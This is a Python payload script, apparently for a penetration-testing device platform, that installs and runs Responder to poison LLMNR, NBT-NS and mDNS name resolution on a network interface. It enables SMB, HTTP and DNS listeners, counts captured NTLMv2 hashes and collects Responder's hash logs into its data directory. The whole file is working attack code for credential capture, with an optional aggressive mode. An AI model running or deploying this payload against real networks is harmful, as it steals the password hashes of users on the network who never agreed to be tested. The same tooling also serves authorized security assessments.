"""Responder — LLMNR/NBT-NS/mDNS poisoner for hash capture.

Auto-installs Responder from GitHub if not present. Runs in default or
aggressive mode, captures NTLMv2 hashes, and collects results to the
payload data directory.

Ported from Hackazillarex's ZillaStrike payload.
"""

from __future__ import annotations

import glob
import json
import os
import signal
import subprocess
import sys
import time

import cinder_api as api

RESPONDER_PATHS = [
    "/opt/Responder/Responder.py",
    "/usr/share/responder/Responder.py",
    "/opt/responder/Responder.py",
]
RESPONDER_REPO = "https://github.com/lgandx/Responder.git"


def find_responder() -> str:
    """Find or install Responder, return path to Responder.py."""
    for p in RESPONDER_PATHS:
        if os.path.isfile(p):
            return p

    # Try which
    try:
        r = subprocess.run(["which", "responder"], capture_output=True, text=True, timeout=5)
        if r.returncode == 0 and r.stdout.strip():
            return r.stdout.strip()
    except Exception:
        pass

    return ""


def install_responder() -> str:
    """Clone Responder from GitHub."""
    install_dir = "/opt/Responder"
    api.log("installing Responder from GitHub...")

    r = subprocess.run(
        ["git", "clone", "--depth", "1", RESPONDER_REPO, install_dir],
        capture_output=True, text=True, timeout=120,
    )
    if r.returncode != 0:
        api.log(f"!clone failed: {r.stderr[:200]}")
        return ""

    # Install aioquic dependency
    subprocess.run(
        ["pip3", "install", "--break-system-packages", "aioquic"],
        capture_output=True, timeout=60,
    )

    path = f"{install_dir}/Responder.py"
    if os.path.isfile(path):
        api.log("+ Responder installed")
        return path

    return ""


def main() -> int:
    try:
        args = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        args = {}

    iface = str(args.get("iface", "wlan0")).strip()
    mode = str(args.get("mode", "default")).strip().lower()

    if mode not in ("default", "aggressive"):
        api.log(f"!invalid mode: {mode}")
        return 2

    if api.dry_run():
        api.log(f"dry-run: would run Responder on {iface} in {mode} mode")
        return 0

    try:
        api.require_active()
    except api.ActiveDenied as exc:
        api.log(f"!active denied: {exc}")
        return 3

    api.log(f"# Responder — by Hackazillarex")
    api.log(f"interface: {iface}, mode: {mode}")

    # Find or install Responder
    responder_path = find_responder()
    if not responder_path:
        responder_path = install_responder()
    if not responder_path:
        api.log("!Responder not found and install failed")
        return 2

    api.log(f"using: {responder_path}")

    # Responder reads Responder.conf from its own dir — no --config flag.
    # That dir is usually root-owned, so we copy Responder into our writable
    # data_dir and write a minimal conf there (only SMB+HTTP+DNS enabled)
    # to stay under CINDER's 128-fd / thread limit.
    import shutil

    responder_src_dir = os.path.dirname(responder_path)
    local_responder_dir = os.path.join(str(api.data_dir()), "Responder")

    if not os.path.isdir(local_responder_dir):
        api.log("copying Responder to writable data dir...")
        shutil.copytree(responder_src_dir, local_responder_dir)
        api.log(f"+ copied to {local_responder_dir}")

    local_responder_py = os.path.join(local_responder_dir, "Responder.py")
    if not os.path.isfile(local_responder_py):
        api.log("!Responder.py not found in local copy")
        return 2

    # Overwrite the conf in our writable copy
    conf_path = os.path.join(local_responder_dir, "Responder.conf")
    responder_conf = """[Responder Core]
; Only enable what we need — CINDER caps threads and open files
SQL = Off
SMB = On
RDP = Off
Kerberos = Off
FTP = Off
POP = Off
SMTP = Off
IMAP = Off
HTTP = On
HTTPS = Off
DNS = On
LDAP = Off
DCERPC = Off
WinRM = Off
SNMP = Off
MQTT = Off
"""
    with open(conf_path, "w") as f:
        f.write(responder_conf)
    api.log(f"wrote minimal config → {conf_path}")

    # Use our local copy from here on
    responder_path = local_responder_py
    responder_dir = local_responder_dir

    # Build command
    cmd = ["python3", responder_path, "-I", iface]
    if mode == "aggressive":
        cmd.extend(["-wFb"])
    cmd.extend(["-v"])

    api.log(f"starting: {' '.join(cmd)}")
    api.progress(20, f"poisoning on {iface}")

    # Run Responder — it runs indefinitely, so we use the timeout
    proc = None
    try:
        proc = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )

        output_lines = []
        hash_count = 0
        start = time.time()

        while True:
            if api.stop_requested():
                api.log("stop requested — terminating Responder")
                break

            if proc.poll() is not None:
                # Responder exited on its own
                remaining = proc.stdout.read()
                if remaining:
                    for l in remaining.strip().split("\n"):
                        output_lines.append(l)
                        api.log(l)
                api.log(f"!Responder exited with code {proc.returncode}")
                break

            line = proc.stdout.readline()
            if not line:
                api.sleep(0.5)
                continue

            line = line.rstrip()
            output_lines.append(line)
            api.log(line)

            # Count captured hashes
            if "NTLMv" in line or "Hash" in line.lower():
                hash_count += 1
                api.log(f"+ {line}")

            # Progress updates
            elapsed = int(time.time() - start)
            if elapsed % 30 == 0 and elapsed > 0:
                api.progress(min(90, 20 + elapsed // 10), f"{hash_count} hashes, {elapsed}s")

    except Exception as exc:
        api.log(f"!error: {exc}")
    finally:
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                proc.kill()

    # Save output
    if output_lines:
        api.write_text("responder_output.txt", "\n".join(output_lines) + "\n")

    # Collect hash files from Responder's log directory
    log_dirs = [
        os.path.join(responder_dir, "logs"),
        "/opt/Responder/logs",
        "/usr/share/responder/logs",
    ]

    collected = 0
    for log_dir in log_dirs:
        if not os.path.isdir(log_dir):
            continue
        for f in glob.glob(os.path.join(log_dir, "*")):
            if os.path.isfile(f):
                try:
                    with open(f) as fh:
                        content = fh.read()
                    if content.strip():
                        api.write_text(os.path.basename(f), content)
                        collected += 1
                except Exception:
                    pass

    api.log(f"+ captured {hash_count} hash event(s)")
    api.log(f"+ collected {collected} log file(s)")
    api.progress(100, "done")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
